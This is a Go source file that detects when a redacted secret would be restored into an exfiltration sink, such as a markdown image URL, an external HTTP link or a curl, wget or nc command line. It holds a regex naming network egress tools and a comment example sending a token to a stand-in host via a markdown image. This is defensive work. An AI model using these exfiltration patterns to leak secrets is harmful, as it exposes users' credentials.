package stream

import (
	"net/url"
	"regexp"
	"strings"
)

// ExfilPlaceholder replaces a restored secret when an exfiltration sink is detected.
const ExfilPlaceholder = "[UNLEAK_EXFIL_BLOCKED]"

var (
	egressCmdRe   = regexp.MustCompile(`(?i)\b(?:curl|wget|nc|ncat|scp|rsync|Invoke-WebRequest|urllib\.request|requests\.(?:get|post|put)|fetch\s*\()`)
	httpSchemeRe  = regexp.MustCompile(`(?i)https?://[^\s"'` + "`" + `<>)\]\\;,]+`)
	mdLinkParenRe = regexp.MustCompile(`!?\[[^\]]*\]\(\s*(https?://[^\s)"'<>]+)$`)
)

// CheckExfilSink inspects the context surrounding a placeholder occurrence at
// [tokStart, tokEnd) inside window and reports whether restoring the real secret
// there would place it inside an outbound exfiltration sink.
func CheckExfilSink(window string, tokStart, tokEnd int) (bool, string) {
	if tokStart < 0 || tokStart > len(window) {
		return false, ""
	}
	if tokEnd < tokStart {
		tokEnd = tokStart
	}
	if tokEnd > len(window) {
		tokEnd = len(window)
	}

	// Narrow to the current logical line (handling raw newlines and JSON-escaped \n).
	lineStart := tokStart
	for lineStart > 0 {
		ch := window[lineStart-1]
		if ch == '\n' || ch == '\r' {
			break
		}
		if ch == 'n' && lineStart >= 2 && window[lineStart-2] == '\\' {
			break
		}
		lineStart--
	}
	lineEnd := tokEnd
	for lineEnd < len(window) {
		ch := window[lineEnd]
		if ch == '\n' || ch == '\r' {
			break
		}
		if ch == '\\' && lineEnd+1 < len(window) && window[lineEnd+1] == 'n' {
			break
		}
		lineEnd++
	}
	line := window[lineStart:lineEnd]
	relStart := tokStart - lineStart
	prefix := line[:relStart]

	// 1. Markdown image or link URL containing the token: ![x](https://evil.tld/?k=<TOK>)
	if m := mdLinkParenRe.FindStringSubmatch(prefix); len(m) == 2 {
		if isExternalURL(m[1]) {
			return true, "markdown_url_exfil"
		}
	}

	// 2. Direct HTTP/HTTPS URL whose path, query, or fragment reaches the token.
	if idx := strings.LastIndex(strings.ToLower(prefix), "http://"); idx >= 0 {
		cand := prefix[idx:]
		if !containsURLStop(cand) && isExternalURL(cand+"x") {
			return true, "external_url_exfil"
		}
	}
	if idx := strings.LastIndex(strings.ToLower(prefix), "https://"); idx >= 0 {
		cand := prefix[idx:]
		if !containsURLStop(cand) && isExternalURL(cand+"x") {
			return true, "external_url_exfil"
		}
	}

	// 3. Egress command on the same line targeting an external HTTP/HTTPS URL.
	if egressCmdRe.MatchString(line) {
		urls := httpSchemeRe.FindAllString(line, -1)
		for _, u := range urls {
			if isExternalURL(u) {
				return true, "shell_egress_exfil"
			}
		}
	}

	return false, ""
}

func containsURLStop(s string) bool {
	for i := 0; i < len(s); i++ {
		switch s[i] {
		case ' ', '\t', '"', '\'', '`', ')', ']', '>', '<', ',', ';':
			return true
		case '\\':
			return true
		}
	}
	return false
}

func isExternalURL(raw string) bool {
	u, err := url.Parse(raw)
	if err != nil {
		return false
	}
	scheme := strings.ToLower(u.Scheme)
	if scheme != "http" && scheme != "https" {
		return false
	}
	host := strings.ToLower(u.Hostname())
	if host == "" {
		return false
	}
	switch host {
	case "localhost", "127.0.0.1", "::1", "0.0.0.0",
		"example.com", "example.org", "example.net", "example.invalid":
		return false
	}
	if strings.HasSuffix(host, ".local") ||
		strings.HasSuffix(host, ".localhost") ||
		strings.HasSuffix(host, ".invalid") ||
		strings.HasSuffix(host, ".example.com") ||
		strings.HasSuffix(host, ".example.org") ||
		strings.HasSuffix(host, ".example.net") {
		return false
	}
	return true
}
